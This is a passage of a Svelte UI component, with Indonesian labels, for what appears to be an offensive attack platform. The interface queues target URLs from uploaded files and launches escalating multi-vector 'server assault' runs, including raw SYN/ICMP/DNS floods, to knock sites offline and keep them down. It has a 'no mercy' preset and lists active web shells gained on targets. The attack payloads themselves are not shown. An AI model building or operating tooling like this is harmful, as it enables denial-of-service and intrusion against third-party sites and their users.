							class="cyber-input mono"
							type="number"
							min="1000"
							max="60000"
							step="1000"
							value={timeoutMs}
							oninput={onTimeoutInput}
							disabled={isRunning}
						/>
					</label>
				</div>

				<div class="hybrid-block">
					<label class="toggle-row">
						<input type="checkbox" bind:checked={hybridEnabled} disabled={isRunning} />
						<span>
							<strong>SERVER ASSAULT PER LINK</strong> — semua vektor ditembak sekaligus dari
							backend, dieskalasi sampai lumpuh, ditahan, lalu diulang hingga
							{MAX_ASSAULT_ROUNDS} putaran agar target tidak lolos hidup.
						</span>
					</label>

					{#if hybridEnabled}
						<div class="hybrid-grid">
							<label class="field">
								<span class="field-label mono">DURASI VEKTOR (MS)</span>
								<input
									class="cyber-input mono"
									type="number"
									min="1000"
									max="15000"
									step="500"
									bind:value={hybridStageMs}
									disabled={isRunning}
								/>
							</label>
							<label class="field">
								<span class="field-label mono">SIKLUS MAKS</span>
								<input
									class="cyber-input mono"
									type="number"
									min="1"
									max="32"
									bind:value={hybridCycles}
									disabled={isRunning}
								/>
							</label>
							<label class="field">
								<span class="field-label mono">CONCURRENCY / VEKTOR</span>
								<input
									class="cyber-input mono"
									type="number"
									min="1"
									max="128"
									bind:value={hybridConcurrency}
									disabled={isRunning}
								/>
							</label>
							<label class="field">
								<span class="field-label mono">TAHAN LUMPUH (MS)</span>
								<input
									class="cyber-input mono"
									type="number"
									min="0"
									max="30000"
									step="1000"
									bind:value={hybridHoldMs}
									disabled={isRunning}
								/>
							</label>
							<label class="toggle-row compact">
								<input type="checkbox" bind:checked={hybridIncludeRaw} disabled={isRunning} />
								<span>L3/4 raw (SYN/ICMP/DNS)</span>
							</label>
						</div>
						<button
							type="button"
							class="cyber-btn cyber-btn-ghost tanpa-ampun"
							onclick={applyTanpaAmpun}
							disabled={isRunning}
						>
							<CyberIcon name="alert" size={13} />
							<span>TANPA AMPUN · 3s × 24 siklus × 96 · tahan 10s</span>
						</button>
					{/if}
				</div>

				<div class="linear-note mono">
					<CyberIcon name="lock" size={12} />
					<span>Antrian per link. Backend menembak semua vektor, memverifikasi lumpuh, dan menahan target.</span>
				</div>

				<div class="control-actions">
					{#if !isRunning}
						<button
							type="button"
							class="cyber-btn cyber-btn-primary"
							onclick={startAttack}
							disabled={counts.queued === 0 || scanning}
						>
							<CyberIcon name="play" size={14} />
							<span>{hybridEnabled ? 'START HYBRID' : 'START QUEUE'}</span>
						</button>
					{:else if isPaused}
						<button type="button" class="cyber-btn cyber-btn-primary" onclick={resumeAttack}>
							<CyberIcon name="play" size={14} />
							<span>RESUME</span>
						</button>
					{:else}
						<button type="button" class="cyber-btn" onclick={pauseAttack}>
							<CyberIcon name="minimize" size={14} />
							<span>PAUSE</span>
						</button>
					{/if}

					<button
						type="button"
						class="cyber-btn cyber-btn-danger"
						onclick={stopAttack}
						disabled={!isRunning && !scanning}
					>
						<CyberIcon name="x" size={14} />
						<span>STOP</span>
					</button>
					<button
						type="button"
						class="cyber-btn cyber-btn-ghost"
						onclick={retryFailed}
						disabled={isRunning || counts.failed + counts.blocked === 0}
					>
						<CyberIcon name="refresh" size={14} />
						<span>RETRY FAILED</span>
					</button>
					<button
						type="button"
						class="cyber-btn cyber-btn-ghost"
						onclick={resetResults}
						disabled={isRunning || counts.total === 0}
					>
						<CyberIcon name="eraser" size={14} />
						<span>RESET</span>
					</button>
				</div>

				{#if runError}
					<div class="inline-alert error">
						<CyberIcon name="alert" size={14} />
						<span>{runError}</span>
					</div>
				{/if}

				<div class="overall-block">
					<div class="overall-head mono">
						<span>OVERALL ATTACK PROGRESS</span>
						<strong>{overallProgress}%</strong>
					</div>
					<div
						class="overall-track"
						role="progressbar"
						aria-valuemin="0"
						aria-valuemax="100"
						aria-valuenow={overallProgress}
					>
						<span style={`width: ${overallProgress}%`}></span>
					</div>
					<div class="overall-foot mono">
						<span>{finishedCount}/{counts.total} selesai · {counts.running} aktif · {counts.queued} antri</span>
						<span>alive rate {aliveRate}%</span>
					</div>
				</div>

				{#if currentUrl}
					<div class="current-target">
						<span class="current-label mono">CURRENT TARGET</span>
						<span class="current-url mono">{currentUrl}</span>
					</div>
				{/if}
			</div>
		</div>
	</div>

	<AttackArsenal targets={items} notify={notify} />

	<div class="cyber-panel queue-panel">
		<div class="cyber-panel-header">
			<div class="terminal-label">
				<CyberIcon name="layers" size={15} />
				<span>Attack Queue</span>
			</div>
			<div class="queue-header-right">
				<span class="micro-pill mono">{filteredItems.length} LINK</span>
				<span class="isolation-pill mono">
					<CyberIcon name="lock" size={11} />
					ISOLATED {clientIp || '—'}
				</span>
				<div class="export-group" role="group" aria-label="Ekspor hasil serangan">
					<button
						type="button"
						class="cyber-btn cyber-btn-ghost export-btn"
						onclick={() => exportAttackResults('json')}
						disabled={items.length === 0}
						title="Unduh snapshot hasil serangan sebagai JSON (bisa dipakai saat antrian berjalan)"
					>
						<CyberIcon name="download" size={13} />
						<span>EXPORT JSON</span>
					</button>
					<button
						type="button"
						class="cyber-btn cyber-btn-ghost export-btn"
						onclick={() => exportAttackResults('csv')}
						disabled={items.length === 0}
						title="Unduh snapshot hasil serangan sebagai CSV (bisa dipakai saat antrian berjalan)"
					>
						<CyberIcon name="download" size={13} />
						<span>EXPORT CSV</span>
					</button>
				</div>
				<button
					type="button"
					class="cyber-btn cyber-btn-danger clear-queue-btn"
					onclick={clearQueue}
					disabled={isRunning || counts.total === 0}
					title="Bersihkan seluruh target dari Attack Queue"
				>
					<CyberIcon name="trash" size={13} />
					<span>BERSIHKAN QUEUE</span>
				</button>
			</div>
		</div>

		<div class="queue-toolbar">
			<div class="filter-tabs" role="tablist" aria-label="Filter antrian">
				<button
					type="button"
					class:active={filter === 'all'}
					onclick={() => setFilter('all')}
				>ALL {counts.total}</button>
				<button
					type="button"
					class:active={filter === 'queued'}
					onclick={() => setFilter('queued')}
				>QUEUED {counts.queued}</button>
				<button
					type="button"
					class:active={filter === 'running'}
					onclick={() => setFilter('running')}
				>RUNNING {counts.running}</button>
				<button
					type="button"
					class:active={filter === 'success'}
					onclick={() => setFilter('success')}
				>ALIVE {counts.success}</button>
				<button
					type="button"
					class:active={filter === 'blocked'}
					onclick={() => setFilter('blocked')}
				>BLOCKED {counts.blocked}</button>
				<button
					type="button"
					class:active={filter === 'failed'}
					onclick={() => setFilter('failed')}
				>FAILED {counts.failed}</button>
				<button
					type="button"
					class:active={filter === 'down'}
					onclick={() => setFilter('down')}
				>LUMPUH {counts.down}</button>
			</div>

			<div class="search-box">
				<CyberIcon name="search" size={14} />
				<input
					class="mono"
					type="search"
					placeholder="Cari URL, domain, atau file…"
					value={searchTerm}
					oninput={onSearchInput}
				/>
			</div>
		</div>

		<div class="queue-body">
			{#if items.length === 0}
				<div class="empty-state large">
					<CyberIcon name="send" size={28} />
					<strong>Belum ada target di antrian.</strong>
					<span>Scan dokumen CSV/JSON yang sudah diunggah untuk mulai menyerang.</span>
				</div>
			{:else if filteredItems.length === 0}
				<div class="empty-state large">
					<strong>Tidak ada link pada filter ini.</strong>
					<span>Ganti filter atau kata kunci pencarian.</span>
				</div>
			{:else}
				<div class="target-list">
					{#each pagedItems as item, index (item.id)}
						{@const meta = STATUS_META[item.status]}
						{@const statusLabel = item.result?.status
							? `HTTP ${item.result.status}`
							: item.result?.error_kind ?? ''}
						<article class="target-row" class:active={item.status === 'attacking'}>
							<div class="target-top">
								<span class="target-index mono">
									{String((page - 1) * pageSize + index + 1).padStart(4, '0')}
								</span>
								<div class="target-main">
									<div class="target-url mono" title={item.url}>{item.url}</div>
									<div class="target-meta mono">
										<span>{item.registered_domain || 'unknown-domain'}</span>
										<span>·</span>
										<span title={item.source_path}>{item.source_name}</span>
										{#if item.source_row}
											<span>· row {item.source_row}</span>
										{/if}
										{#if item.source_kind}
											<span>· {item.source_kind.toUpperCase()}</span>
										{/if}
									</div>
								</div>
								<span class="status-badge {meta.className} mono">{meta.label}</span>
							</div>

							{#if item.status === 'attacking' && item.stage}
								<div class="stage-line mono">
									<span>{item.stage}</span>
									<span>{Math.round(item.progress)}%</span>
								</div>
							{/if}

							<div
								class="attack-progress {meta.className}"
								role="progressbar"
								aria-label={`Progress ${item.url}`}
								aria-valuemin="0"
								aria-valuemax="100"
								aria-valuenow={Math.round(item.progress)}
							>
								<span style={`width: ${Math.max(0, Math.min(100, item.progress))}%`}></span>
							</div>

							<div class="target-foot">
								<div class="result-line mono">
									{#if item.status === 'down'}
										<span class="status-down">LUMPUH · target berhenti merespons</span>
									{:else if item.result}
										<span class:status-success={item.status === 'success'} class:status-blocked={item.status === 'blocked'} class:status-failed={item.status === 'failed'}>
											{statusLabel || 'RESPONSE'}
										</span>
										<span>· {item.result.latency_ms}ms</span>
										{#if item.result.queue_wait_ms > 0}
											<span>· queue {item.result.queue_wait_ms}ms</span>
										{/if}
										{#if item.result.final_url && item.result.final_url !== item.url}
											<span class="redirect-detail" title={item.result.final_url}>
												· redirected {item.result.final_url}
											</span>
										{/if}
									{:else if item.error}
										<span class="status-failed">{item.error.slice(0, 190)}</span>
									{:else if item.status === 'attacking'}
										<span>{item.stage ?? 'Menyerang target…'}</span>
									{:else if item.status === 'waiting'}
										<span>Menunggu giliran…</span>
									{:else}
										<span>Belum diserang</span>
									{/if}
									{#if (item.result || item.status === 'down') && (item.error || item.result?.error)}
										<span class="status-failed" title={item.error ?? item.result?.error ?? ''}>
											· Alasan: {(item.error ?? item.result?.error ?? '').slice(0, 190)}
										</span>
									{/if}
									{#if item.hybrid}
										<span class="hybrid-summary">
											· {item.hybrid.stages} vektor · {item.hybrid.cycles} siklus ·
											{item.hybrid.sent.toLocaleString('id-ID')} paket ·
											{formatBytes(item.hybrid.bytes_sent)}
											{#if item.hybrid.findings > 0}· {item.hybrid.findings} temuan{/if}
										</span>
									{/if}
								</div>
								<div class="target-actions">
									{#if item.finishedAt}
										<span class="finish-time mono">{formatTimestamp(new Date(item.finishedAt))}</span>
									{/if}
									<a
										class="open-link mono"
										href={item.url}
										target="_blank"
										rel="noreferrer noopener"
										title="Buka target di tab baru"
									>
										<CyberIcon name="chevron-right" size={12} />
										OPEN
									</a>
								</div>
							</div>
							{#if item.hybrid?.shells && item.hybrid.shells.length > 0}
								<div class="shell-list mono">
									<span class="shell-list-label">SHELL AKTIF</span>
									{#each item.hybrid.shells as shell (shell)}
										<a
											class="shell-link"
											href={shell}
											target="_blank"
											rel="noreferrer noopener"
											title="Buka shell di tab baru"
										>{shell}</a>
									{/each}
								</div>
							{/if}
							{#if item.hybrid?.stageFailures && item.hybrid.stageFailures.length > 0}
								<div class="stage-failures mono">
									{#each item.hybrid.stageFailures as sf, sfIdx (`${item.id}-sf-${sfIdx}`)}
										<span class="stage-failure-chip" title={sf.reason}>
											<strong>[{sf.stage}]</strong> {sf.reason}
										</span>
									{/each}
								</div>
							{/if}
						</article>
					{/each}
				</div>

				{#if totalPages > 1}
					<div class="pagination mono">
						<button type="button" onclick={() => (page = Math.max(1, page - 1))} disabled={page <= 1}>
							<CyberIcon name="chevron-left" size={13} />
							PREV
						</button>
						<span>PAGE {page} / {totalPages}</span>
						<button
							type="button"
							onclick={() => (page = Math.min(totalPages, page + 1))}
							disabled={page >= totalPages}
						>
							NEXT
							<CyberIcon name="chevron-right" size={13} />
						</button>
					</div>
				{/if}
			{/if}
		</div>
	</div>

	<div class="cyber-panel log-panel">
		<div class="cyber-panel-header">
			<div class="terminal-label">
				<CyberIcon name="terminal" size={15} />
				<span>Attack Log</span>
			</div>
			<span class="micro-pill mono">{logEntries.length} EVENT</span>
		</div>
		<div class="log-body">
			{#if logEntries.length === 0}
				<div class="log-empty mono">// waiting for first target scan…</div>
			{:else}
				{#each [...logEntries].reverse() as entry (entry.id)}
					<div class="log-line mono">
						<span class="log-time">{entry.time}</span>
						<span class="log-level level-{entry.level.toLowerCase()}">[{entry.level}]</span>
						<span class="log-message">{entry.message}</span>
					</div>
				{/each}
			{/if}
		</div>
	</div>
</section>

<style>
	.attack-wrap {
		display: flex;
		flex-direction: column;
		gap: 0.85rem;
		padding-bottom: 1rem;
	}

	.attack-hero {
		overflow: hidden;
	}

	.hero-badges,
	.queue-header-right,
	.target-actions,
	.control-actions,
	.source-actions,
	.overall-head,
	.overall-foot,
	.current-target,
	.linear-note {
		display: flex;
		align-items: center;
		flex-wrap: wrap;
	}

	.hero-badges,
	.queue-header-right {
		gap: 0.45rem;
	}

	.export-group {
		display: inline-flex;
		align-items: center;
		flex-wrap: wrap;
		gap: 0.35rem;
	}

	.clear-queue-btn,
	.export-btn {
		padding: 0.28rem 0.6rem;
		font-size: 0.68rem;
		min-height: 0;
	}

	.ip-badge,
	.isolation-pill {
		display: inline-flex;
		align-items: center;
		gap: 0.32rem;
		padding: 0.25rem 0.55rem;
		border-radius: 999px;
		border: 1px solid var(--csv-border);
		background: var(--csv-bg);
		color: var(--csv-accent);
		font-size: 0.68rem;
		font-weight: 700;
	}

	.hero-body {
		padding: 1.15rem 1.25rem 1.25rem;
		display: grid;
		grid-template-columns: minmax(0, 1.4fr) minmax(310px, 0.8fr);
		gap: 1.1rem;
		align-items: end;
	}

	.prompt-line {
		margin: 0 0 0.42rem;
		font-size: 0.76rem;
		color: var(--text-secondary);
	}

	.prompt-host {
		color: var(--cyber-cyan);
		font-weight: 700;
	}

	.prompt-path {
		color: var(--cyber-sky);
	}

	.hero-title {
		margin: 0;
		font-size: clamp(1.5rem, 2.8vw, 2.25rem);
		line-height: 1.06;
		letter-spacing: 0.03em;
		text-transform: uppercase;
		color: var(--text-heading);
	}

	.hero-desc {
		margin: 0.6rem 0 0;
		max-width: 72ch;
		font-size: 0.87rem;
		color: var(--text-secondary);
	}

	.hero-stats {
		display: grid;
		grid-template-columns: repeat(2, minmax(0, 1fr));
		gap: 0.45rem;
	}

	.stat-cell {
		padding: 0.62rem 0.7rem;
		border-radius: var(--radius-sm);
		border: 1px solid var(--border-dim);
		background: var(--bg-subpanel);
		display: flex;
		flex-direction: column;
		gap: 0.2rem;
	}

	.stat-label {
		font-size: 0.6rem;
		letter-spacing: 0.09em;
		color: var(--text-muted);
	}

	.stat-value {
		font-size: 1.22rem;
		line-height: 1;
		color: var(--text-heading);
	}

	.attack-grid {
		display: grid;
		grid-template-columns: minmax(0, 1fr) minmax(0, 1fr);
		gap: 0.85rem;
	}

	.panel-body {
		padding: 0.95rem;
		display: flex;
		flex-direction: column;
		gap: 0.72rem;
	}

	.field {
		display: flex;
		flex-direction: column;
		gap: 0.28rem;
		min-width: 0;
	}

	.field-label {
		font-size: 0.62rem;
		letter-spacing: 0.075em;
		color: var(--text-muted);
	}

	.toggle-row {
		display: flex;
		align-items: flex-start;
		gap: 0.45rem;
		font-size: 0.78rem;
		color: var(--text-secondary);
		line-height: 1.35;
	}

	.toggle-row input {
		margin-top: 0.14rem;
		accent-color: var(--cyber-blue);
	}

	.toggle-row code {
		font-family: var(--font-mono);
		color: var(--cyber-sky);
		font-size: 0.72rem;
	}

	.source-actions {
		gap: 0.55rem;
		justify-content: space-between;
	}

	.source-note,
	.micro-pill {
		font-size: 0.63rem;
		color: var(--text-muted);
	}

	.micro-pill {
		padding: 0.18rem 0.45rem;
		border-radius: 999px;
		border: 1px solid var(--border-dim);
		background: var(--bg-toolbar);
	}

	.file-list {
		border: 1px solid var(--border-dim);
		border-radius: var(--radius-sm);
		background: var(--bg-log);
		overflow: hidden;
		max-height: 220px;
		overflow-y: auto;
	}

	.file-row {
		display: flex;
		align-items: center;
		justify-content: space-between;
		gap: 0.65rem;
		padding: 0.46rem 0.58rem;
		border-bottom: 1px solid var(--border-subtle);
	}

	.file-row:last-child {
		border-bottom: none;
	}

	.file-main {
		min-width: 0;
		display: flex;
		flex-direction: column;
		gap: 0.1rem;
	}

	.file-name {
		font-size: 0.72rem;
		color: var(--text-primary);
		overflow: hidden;
		text-overflow: ellipsis;
		white-space: nowrap;
	}

	.file-path {
		font-size: 0.59rem;
		color: var(--text-muted);
		overflow: hidden;
		text-overflow: ellipsis;
		white-space: nowrap;
	}

	.file-meta {
		display: flex;
		flex-direction: column;
		align-items: flex-end;
		font-size: 0.6rem;
		color: var(--text-muted);
		white-space: nowrap;
	}

	.more-files {
		padding: 0.4rem 0.58rem;
		font-size: 0.62rem;
		color: var(--text-muted);
	}

	.empty-state {
		padding: 0.85rem;
		display: flex;
		flex-direction: column;
		gap: 0.24rem;
		font-size: 0.75rem;
		color: var(--text-secondary);
	}

	.empty-state.large {
		padding: 2.2rem 1rem;
		align-items: center;
		text-align: center;
		gap: 0.4rem;
	}

	.empty-state.large :global(svg) {
		color: var(--cyber-cyan);
		margin-bottom: 0.25rem;
	}

	.inline-alert {
		display: flex;
		align-items: flex-start;
		gap: 0.42rem;
		padding: 0.5rem 0.6rem;
		border-radius: var(--radius-sm);
		font-size: 0.74rem;
		line-height: 1.35;
	}

	.inline-alert.error {
		border: 1px solid var(--btn-danger-border);
		background: var(--btn-danger-bg);
		color: var(--btn-danger-text);
	}

	.inline-alert.warn {
		border: 1px solid var(--notice-border);
		background: var(--notice-bg);
		color: var(--notice-text);
	}

	.skipped-details {
		font-size: 0.68rem;
		color: var(--text-muted);
	}

	.skipped-details summary {
		cursor: pointer;
	}

	.skipped-details ul {
		margin: 0.35rem 0 0;
		padding-left: 1rem;
		display: flex;
		flex-direction: column;
		gap: 0.2rem;
		word-break: break-word;
	}

	.control-pair {
		display: grid;
		grid-template-columns: repeat(2, minmax(0, 1fr));
		gap: 0.55rem;
	}

	.linear-note {
		gap: 0.35rem;
		font-size: 0.66rem;
		color: var(--text-muted);
	}

	.control-actions {
		gap: 0.4rem;
	}

	.overall-block {
		margin-top: 0.2rem;
		padding: 0.62rem;
		border: 1px solid var(--border-dim);
		border-radius: var(--radius-sm);
		background: var(--bg-subpanel);
		display: flex;
		flex-direction: column;
		gap: 0.4rem;
	}

	.overall-head,
	.overall-foot {
		justify-content: space-between;
		gap: 0.6rem;
		font-size: 0.62rem;
		color: var(--text-muted);
	}

	.overall-head strong {
		color: var(--cyber-cyan);
		font-size: 0.8rem;
	}

	.overall-track {
		height: 10px;
		border-radius: 999px;
		background: var(--bg-log);
		border: 1px solid var(--border-subtle);
		overflow: hidden;
	}

	.overall-track span {
		display: block;
		height: 100%;
		background: linear-gradient(90deg, #0284c7, #22d3ee, #34d399);
		transition: width 180ms ease;
	}

	.overall-foot {
		font-size: 0.58rem;
	}

	.current-target {
		gap: 0.45rem;
		padding: 0.42rem 0.55rem;
		border-radius: var(--radius-sm);
		background: var(--csv-bg);
		border: 1px solid var(--csv-border);
	}

	.current-label {
		font-size: 0.58rem;
		font-weight: 700;
		color: var(--csv-accent);
	}

	.current-url {
		min-width: 0;
		font-size: 0.66rem;
		color: var(--text-secondary);
		overflow: hidden;
		text-overflow: ellipsis;
		white-space: nowrap;
	}

	.queue-panel {
		overflow: hidden;
	}

	.queue-toolbar {
		padding: 0.6rem 0.7rem;
		display: flex;
		align-items: center;
		justify-content: space-between;
		gap: 0.55rem;
		border-bottom: 1px solid var(--border-dim);
		background: var(--bg-toolbar);
	}

	.filter-tabs {
		display: flex;
		align-items: center;
		flex-wrap: wrap;
		gap: 0.24rem;
	}

	.filter-tabs button {
		padding: 0.24rem 0.5rem;
		border-radius: 999px;
		border: 1px solid var(--border-dim);
		background: transparent;
		color: var(--text-muted);
		font-family: var(--font-mono);
		font-size: 0.58rem;
		font-weight: 700;
		cursor: pointer;
	}

	.filter-tabs button:hover,
	.filter-tabs button.active {
		color: var(--text-heading);
		border-color: var(--border-mid);
		background: var(--bg-hover);
	}

	.filter-tabs button.active {
		color: var(--cyber-cyan);
	}

	.search-box {
		display: inline-flex;
		align-items: center;
		gap: 0.35rem;
		padding: 0.28rem 0.5rem;
		border-radius: var(--radius-sm);
		border: 1px solid var(--border-dim);
		background: var(--bg-input);
		color: var(--text-muted);
		min-width: min(330px, 38vw);
	}

	.search-box input {
		border: none;
		outline: none;
		background: transparent;
		color: var(--text-primary);
		font-size: 0.68rem;
		width: 100%;
	}

	.queue-body {
		padding: 0.6rem;
	}

	.target-list {
		display: flex;
		flex-direction: column;
		gap: 0.35rem;
	}

	.target-row {
		border: 1px solid var(--border-dim);
		border-radius: var(--radius-sm);
		background: var(--bg-subpanel);
		padding: 0.5rem 0.58rem;
		display: flex;
		flex-direction: column;
		gap: 0.34rem;
		transition: border-color 120ms ease, background 120ms ease;
	}

	.target-row.active {
		border-color: var(--border-glow);
		background: var(--bg-hover);
		box-shadow: var(--shadow-glow);
	}

	.target-top {
		display: flex;
		align-items: flex-start;
		gap: 0.5rem;
	}

	.target-index {
		flex-shrink: 0;
		font-size: 0.6rem;
		color: var(--text-muted);
		padding-top: 0.14rem;
	}

	.target-main {
		min-width: 0;
		flex: 1;
	}

	.target-url {
		font-size: 0.72rem;
		color: var(--text-primary);
		overflow: hidden;
		text-overflow: ellipsis;
		white-space: nowrap;
	}

	.target-meta {
		margin-top: 0.1rem;
		display: flex;
		flex-wrap: wrap;
		gap: 0.25rem;
		font-size: 0.58rem;
		color: var(--text-muted);
	}

	.status-badge {
		flex-shrink: 0;
		padding: 0.18rem 0.46rem;
		border-radius: 999px;
		border: 1px solid var(--border-dim);
		font-size: 0.56rem;
		font-weight: 700;
		letter-spacing: 0.04em;
	}

	.status-queued {
		color: var(--text-muted);
		background: var(--bg-toolbar);
	}

	.status-waiting {
		color: var(--status-warn);
		background: var(--notice-bg);
		border-color: var(--notice-border);
	}

	.status-attacking {
		color: var(--cyber-cyan);
		background: var(--badge-cyan-bg);
		border-color: var(--badge-cyan-border);
	}

	.status-success {
		color: var(--status-ok);
	}

	.status-badge.status-success {
		background: var(--csv-bg);
		border-color: var(--csv-border);
	}

	.status-blocked {
		color: var(--status-warn);
	}

	.status-badge.status-blocked {
		background: var(--notice-bg);
		border-color: var(--notice-border);
	}

	.status-failed {
		color: var(--status-danger);
	}

	.status-badge.status-failed {
		background: var(--btn-danger-bg);
		border-color: var(--btn-danger-border);
	}

	.status-down {
		color: #a3e635;
	}

	.status-badge.status-down {
		background: rgba(163, 230, 53, 0.12);
		border-color: rgba(163, 230, 53, 0.42);
	}

	.attack-progress {
		height: 6px;
		border-radius: 999px;
		background: var(--bg-log);
		border: 1px solid var(--border-subtle);
		overflow: hidden;
	}

	.attack-progress span {
		display: block;
		height: 100%;
		background: var(--text-muted);
		transition: width 160ms linear;
	}

	.attack-progress.status-waiting span {
		background: var(--status-warn);
	}

	.attack-progress.status-attacking span {
		background: linear-gradient(90deg, #0284c7, #22d3ee);
		animation: pulse-stripe 900ms ease-in-out infinite alternate;
	}

	.attack-progress.status-success span {
		background: var(--status-ok);
	}

	.attack-progress.status-blocked span {
		background: var(--status-warn);
	}

	.attack-progress.status-failed span {
		background: var(--status-danger);
	}

	.attack-progress.status-down span {
		background: linear-gradient(90deg, #65a30d, #a3e635);
	}

	.hybrid-block {
		display: flex;
		flex-direction: column;
		gap: 0.55rem;
		padding: 0.65rem;
		margin: 0.6rem 0;
		border: 1px dashed var(--border-dim);
		background: var(--bg-subpanel);
	}

	.hybrid-grid {
		display: grid;
		grid-template-columns: repeat(3, minmax(0, 1fr));
		gap: 0.5rem;
		align-items: end;
	}

	.tanpa-ampun {
		align-self: flex-start;
	}

	.hybrid-summary {
		color: var(--text-dim);
		display: inline-flex;
		flex-wrap: wrap;
	}

	.stage-failures {
		display: flex;
		flex-wrap: wrap;
		gap: 0.35rem;
		margin-top: 0.35rem;
	}

	.stage-failure-chip {
		font-size: 0.68rem;
		color: #fca5a5;
		background: rgba(248, 113, 113, 0.08);
		border: 1px solid rgba(248, 113, 113, 0.28);
		padding: 0.14rem 0.42rem;
		word-break: break-word;
	}

	.stage-line {
		display: flex;
		justify-content: space-between;
		gap: 0.5rem;
		margin: 0.25rem 0 0.3rem;
		font-size: 0.66rem;
		color: var(--cyber-cyan);
		letter-spacing: 0.04em;
	}

	.shell-value {
		color: #a3e635;
	}

	.shell-list {
		display: flex;
		flex-wrap: wrap;
		align-items: center;
		gap: 0.35rem;
		margin-top: 0.4rem;
	}

	.shell-list-label {
		font-size: 0.6rem;
		letter-spacing: 0.12em;
		color: #a3e635;
	}

	.shell-link {
		font-size: 0.66rem;
		color: #a3e635;
		background: rgba(163, 230, 53, 0.1);
		border: 1px solid rgba(163, 230, 53, 0.35);
		padding: 0.12rem 0.4rem;
		text-decoration: none;
		word-break: break-all;
	}

	.shell-link:hover {
		background: rgba(163, 230, 53, 0.2);
	}

	@keyframes pulse-stripe {
		from {
			opacity: 0.62;
		}
		to {
			opacity: 1;
		}
	}

	.target-foot {
		display: flex;
		align-items: center;
		justify-content: space-between;
		gap: 0.55rem;
	}

	.result-line {
		min-width: 0;
		font-size: 0.6rem;
		color: var(--text-muted);
		display: flex;
		flex-wrap: wrap;
		gap: 0.28rem;
	}

	.result-line .redirect-detail {
		overflow: hidden;
		text-overflow: ellipsis;
		white-space: nowrap;
		max-width: 42ch;
	}

	.target-actions {
		gap: 0.45rem;
		flex-shrink: 0;
	}

	.finish-time {
		font-size: 0.58rem;
		color: var(--text-muted);
	}

	.open-link {
		display: inline-flex;
		align-items: center;
		gap: 0.12rem;
		font-size: 0.58rem;
		font-weight: 700;
		color: var(--cyber-sky);
		text-decoration: none;
	}

	.open-link:hover {
		color: var(--cyber-cyan);
	}

	.pagination {
		display: flex;
		align-items: center;
		justify-content: center;
		gap: 0.7rem;
		padding: 0.7rem 0.4rem 0.2rem;
		font-size: 0.62rem;
		color: var(--text-muted);
	}

	.pagination button {
		display: inline-flex;
		align-items: center;
		gap: 0.2rem;
		padding: 0.26rem 0.5rem;
		border-radius: var(--radius-sm);
		border: 1px solid var(--border-dim);
		background: var(--btn-bg);
		color: var(--text-primary);
		font-family: var(--font-mono);
		font-size: 0.6rem;
		cursor: pointer;
	}

	.pagination button:disabled {
		opacity: 0.45;
		cursor: not-allowed;
	}

	.log-panel {
		overflow: hidden;
	}

	.log-body {
		max-height: 240px;
		overflow-y: auto;
		padding: 0.55rem 0.7rem;
		background: var(--bg-log);
		font-size: 0.62rem;
	}

	.log-empty {
		color: var(--text-muted);
	}

	.log-line {
		display: flex;
		align-items: flex-start;
		gap: 0.36rem;
		padding: 0.18rem 0;
		border-bottom: 1px solid var(--border-subtle);
		line-height: 1.35;
	}

	.log-time {
		flex-shrink: 0;
		color: var(--text-muted);
	}

	.log-level {
		flex-shrink: 0;
		font-weight: 700;
	}

	.level-sys {
		color: var(--cyber-sky);
	}

	.level-scan {
		color: var(--status-ok);
	}

	.level-queue {
		color: var(--status-warn);
	}

	.level-hit {
		color: var(--text-primary);
	}

	.level-warn {
		color: var(--status-warn);
	}

	.level-err {
		color: var(--status-danger);
	}

	.log-message {
		min-width: 0;
		color: var(--text-secondary);
		word-break: break-word;
	}

	@media (max-width: 980px) {
		.hero-body,
		.attack-grid {
			grid-template-columns: 1fr;
		}
		.hero-stats {
			grid-template-columns: repeat(4, minmax(0, 1fr));
		}
	}

	@media (max-width: 720px) {
		.hero-stats {
			grid-template-columns: repeat(2, minmax(0, 1fr));
		}
		.queue-toolbar {
			flex-direction: column;
			align-items: stretch;
		}
		.search-box {
			min-width: 0;
			width: 100%;
		}
		.hybrid-grid {
			grid-template-columns: 1fr;
		}
		.target-foot {
			flex-direction: column;
			align-items: flex-start;
		}
		.control-pair {
			grid-template-columns: 1fr;
		}
		.control-actions .cyber-btn {
			flex: 1;
			justify-content: center;
		}
	}

	@media (max-width: 520px) {
		.target-url {
			font-size: 0.66rem;
		}
		.status-badge {
			font-size: 0.52rem;
			padding: 0.15rem 0.35rem;
		}
		.hero-body,
		.panel-body {
			padding: 0.8rem;
		}
	}
</style>
